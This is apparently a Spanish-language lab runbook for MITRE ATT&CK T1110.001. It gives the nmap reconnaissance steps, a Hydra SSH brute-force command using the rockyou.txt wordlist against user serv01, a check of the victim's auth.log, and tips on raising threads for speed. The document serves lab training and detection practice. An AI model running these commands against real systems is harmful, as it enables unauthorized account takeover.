# T1110.001 — Comandos del ataque

## Prerrequisitos

Kali Linux con Hydra instalado. El servicio SSH debe estar activo en la víctima.

```bash
# Verificar que SSH está activo en la víctima (desde Kali)
nmap -p 22 192.168.20.20
```

---

## Fase 1 — Reconocimiento previo

```bash
# Verificar conectividad
ping -c 4 192.168.20.20

# Confirmar servicio SSH y versión
nmap -sV -p 22 192.168.20.20
```

**Resultado esperado:**
```
22/tcp open  ssh  OpenSSH 9.6p1 Ubuntu 3ubuntu13.15
```

---

## Fase 2 — Ataque de fuerza bruta con Hydra

```bash
# Ataque con diccionario rockyou.txt — usuario serv01
hydra -l serv01 -P /usr/share/wordlists/rockyou.txt \
  -t 4 \
  -V \
  ssh://192.168.20.20
```

**Parámetros:**
- `-l serv01` — usuario objetivo
- `-P rockyou.txt` — diccionario de contraseñas (14M entradas)
- `-t 4` — 4 hilos paralelos
- `-V` — modo verbose (muestra cada intento)

---

## Fase 3 — Verificación del impacto

```bash
# Verificar logs en la víctima (Ubuntu)
sudo tail -50 /var/log/auth.log | grep "Invalid user\|Failed password"
```

**Output esperado:**
```
Apr 19 06:04:34 lab-server sshd[2738]: Invalid user serv01 from 192.168.30.101 port 55100
Apr 19 06:04:37 lab-server sshd[2738]: Failed password for invalid user serv01 ...
```

---

## Notas operacionales

- Hydra genera ~4 intentos por segundo con `-t 4`
- Para un ataque más rápido usar `-t 16` (puede bloquear la IP en entornos con fail2ban)
- El diccionario rockyou.txt tiene 14,344,391 entradas — en un lab se puede limitar con `head -n 1000 rockyou.txt > mini.txt`
